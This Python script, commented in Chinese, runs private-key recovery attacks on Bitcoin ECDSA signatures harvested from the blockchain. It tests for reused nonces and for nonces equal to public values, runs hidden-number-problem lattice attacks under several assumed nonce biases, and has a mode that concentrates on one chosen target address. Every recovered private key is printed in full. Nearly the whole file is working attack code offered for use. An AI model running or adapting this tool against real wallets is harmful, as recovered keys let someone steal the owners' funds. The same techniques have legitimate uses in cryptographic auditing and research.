# -*- coding: utf-8 -*-
"""bias_probe.py — sighunt_sigs.tsv 离线泄漏探针（HNP 盲试 + 已知模式）

对 TSV 中每个 (scheme, pubkey) 分组执行：
  1. 全局重复 r 终检（含跨公钥）
  2. 已知公开数据 nonce：k ∈ {z, s, r} → d = r⁻¹(s·k − z)，d·G==Q 硬校验
  3. HNP 格盲试（高位零偏差假设）：b ∈ {128,160,192,224,240,248} 位，
     对应 m ∈ {4,6,8,12,20,40}；成功以 d·G==Q 判定（零误报）
用法：python bias_probe.py [sighunt_sigs.tsv]
"""
import sys
from collections import defaultdict

from btc_key import N, G, scalar_mult, point_add, hash160, decode_address
import mpmath
import poc_hnp
from poc_hnp import recover_privkey

TSV = sys.argv[1] if len(sys.argv) > 1 else "sighunt_sigs.tsv"
TARGET_ADDR = sys.argv[2] if len(sys.argv) > 2 else None
DEEP = len(sys.argv) > 3 and sys.argv[3] == "deep"  # 慢速高维假设（只对 TARGET 组）
SHARD_FROM = int(sys.argv[4]) if len(sys.argv) > 4 else 0   # 分片：处理排序后 [from, to) 组
SHARD_TO = int(sys.argv[5]) if len(sys.argv) > 5 else 10**9
# 精度策略：dim<=14 用 120dps（256 位数 ≈ 78 位十进制，足够）；深度高维用 200
mpmath.mp.dps = 200 if DEEP else 120
poc_hnp.mpmath.mp.dps = mpmath.mp.dps

# ---------------------------------------------------------------- 固定基点 G 快速乘（comb w=8）
_GTAB = None


def _build_gtab():
    """_GTAB[i][v] = v · 256^i · G（i: 字节位 0..31，v: 字节值 1..255）。"""
    global _GTAB
    base = G
    _GTAB = []
    for _ in range(32):
        row = [None]  # v=0 不用
        q = base
        for _ in range(255):
            row.append(q)
            q = point_add(q, base)
        _GTAB.append(row)
        nb = base
        for _ in range(8):
            nb = point_add(nb, nb)
        base = nb


def mul_g(d: int):
    """d·G，固定基点查表版（32 次点加）。"""
    if _GTAB is None:
        _build_gtab()
    acc = None
    for i in range(32):
        v = (d >> (8 * i)) & 0xFF
        if v:
            acc = point_add(acc, _GTAB[i][v]) if acc else _GTAB[i][v]
    return acc

# (bias_bits_of_k, 需要的签名数 m)
HYPOTHESES = [(128, 4), (160, 6), (192, 8), (224, 12)]
DEEP_HYPOTHESES = [(240, 20), (248, 40)]  # dim 22/42，mpmath LLL 很慢，仅深度模式
MAX_SIGS_PER_GROUP = 200  # 系统性偏差抽查 200 个足够；控制纯 Python scalar_mult 开销


def load(path):
    groups = defaultdict(list)  # (scheme, pubkey) -> [(r, s, z)]
    r_map = {}                  # r -> (pubkey, txid, input_idx)
    dups = []
    seen_rows = set()           # 整行去重（API 分页重叠会产生完全相同的行）
    with open(path, encoding="utf-8") as f:
        header = f.readline().rstrip("\n").split("\t")
        zi = header.index("z") if "z" in header else None
        for line in f:
            p = line.rstrip("\n").split("\t")
            if len(p) < 7:
                continue
            addr, scheme, pub, rh, sh = p[0], p[1], p[2], p[3], p[4]
            zh = p[zi] if zi is not None and zi < len(p) else ""
            txid = p[zi + 1] if zi is not None and zi + 1 < len(p) else p[5]
            iidx = p[zi + 2] if zi is not None and zi + 2 < len(p) else p[6]
            if not zh:
                continue
            row_key = (pub, rh, sh, txid, iidx)
            if row_key in seen_rows:
                continue
            seen_rows.add(row_key)
            r, s, z = int(rh, 16), int(sh, 16), int(zh, 16)
            groups[(scheme, pub)].append((r, s, z))
            if r in r_map:
                dups.append((r, r_map[r], (pub, txid, iidx)))
            else:
                r_map[r] = (pub, txid, iidx)
    return groups, dups


def check_known_k(sigs, Q):
    """k ∈ {z, s, r} 假设；返回 (hyp, k, d) 或 None。"""
    for r, s, z in sigs:
        for hyp, k in (("k=z", z), ("k=s", s), ("k=r", r)):
            if not (0 < k < N):
                continue
            d = (pow(r, -1, N) * (s * k - z)) % N
            if d and mul_g(d) == Q:
                return hyp, k, d
    return None


def pub_to_point(pub_hex: str):
    b = bytes.fromhex(pub_hex)
    if len(b) == 33:
        x = int.from_bytes(b[1:], "big")
        from btc_key import P as FP
        y2 = (pow(x, 3, FP) + 7) % FP
        y = pow(y2, (FP + 1) // 4, FP)
        if (y & 1) != (b[0] & 1):
            y = FP - y
        return (x, y)
    if len(b) == 65:
        return (int.from_bytes(b[1:33], "big"), int.from_bytes(b[33:], "big"))
    return None


def main():
    groups, dups = load(TSV)
    n_sigs = sum(len(v) for v in groups.values())
    print(f"[OK] 载入 {n_sigs} 个签名，{len(groups)} 个 (scheme,pubkey) 分组")

    target_h160 = None
    if TARGET_ADDR:
        info = decode_address(TARGET_ADDR)
        target_h160 = info.get("hash") or info.get("program")
        print(f"[OK] 目标地址 {TARGET_ADDR} type={info['type']} h160={target_h160}")

    print(f"[{'HIT' if dups else 'OK'}] 重复 r 检查: {len(dups)} 处")
    for r, a, b in dups[:20]:
        print(f"  [DUP-R] r={r:064x}  {a}  vs  {b}")

    findings = []
    ordered = sorted(groups.items(), key=lambda kv: -len(kv[1]))[SHARD_FROM:SHARD_TO]
    print(f"[OK] 本分片处理 {len(ordered)} 组（shard [{SHARD_FROM}, {SHARD_TO})）")
    for (scheme, pub), sigs in ordered:
        is_target = bool(target_h160) and hash160(bytes.fromhex(pub)).hex() == target_h160
        if DEEP and not is_target:  # 深度模式只跑目标组
            continue
        Q = pub_to_point(pub)
        if Q is None:
            print(f"[WARN] 无法解析公钥 {pub[:20]}...（{scheme}），跳过格试")
            continue
        tag = " [TARGET]" if is_target else ""
        print(f"[*] {scheme} {pub[:16]}... 签名数={len(sigs)}{tag}")
        # 目标分组用全部签名；交易对手分组抽查上限（系统性 bug 是系统性的）
        cap = len(sigs) if is_target else min(len(sigs), 10)
        got = check_known_k(sigs[:cap], Q)
        if got:
            hyp, k, d = got
            findings.append((scheme, pub, hyp, d))
            print(f"  [HIT] 已知模式泄漏 {hyp} -> d={d:064x}")
            continue

        for bound, m in HYPOTHESES + (DEEP_HYPOTHESES if (DEEP and is_target) else []):
            if len(sigs) < m:
                continue
            # 先试前 m 个；失败再试两组不同子集（偏差可能只存在于部分样本）
            # 非目标组只试 1 组子集（控成本）
            subsets = (sigs[:m], sigs[m:2 * m], sigs[-m:]) if is_target else (sigs[:m],)
            for trial, subset in enumerate(subsets):
                if len(subset) < m:
                    continue
                d = recover_privkey(subset, bound, Q)
                if d is not None:
                    findings.append((scheme, pub, f"hnp_msb0_b{bound}_m{m}_t{trial}", d))
                    print(f"  [HIT] HNP 恢复！bound=2^{bound} m={m} d={d:064x}")
                    break
            if findings and findings[-1][1] == pub:
                break

    print("=" * 60)
    if findings:
        print(f"[HIT] 共 {len(findings)} 处泄漏：")
        for scheme, pub, hyp, d in findings:
            print(f"  {scheme} {pub[:16]}... {hyp} d={d:064x}")
    else:
        print("[OK] 未发现任何泄漏（dup-r / k=公开数据 / HNP 高位零偏差全部阴性）")


if __name__ == "__main__":
    main()
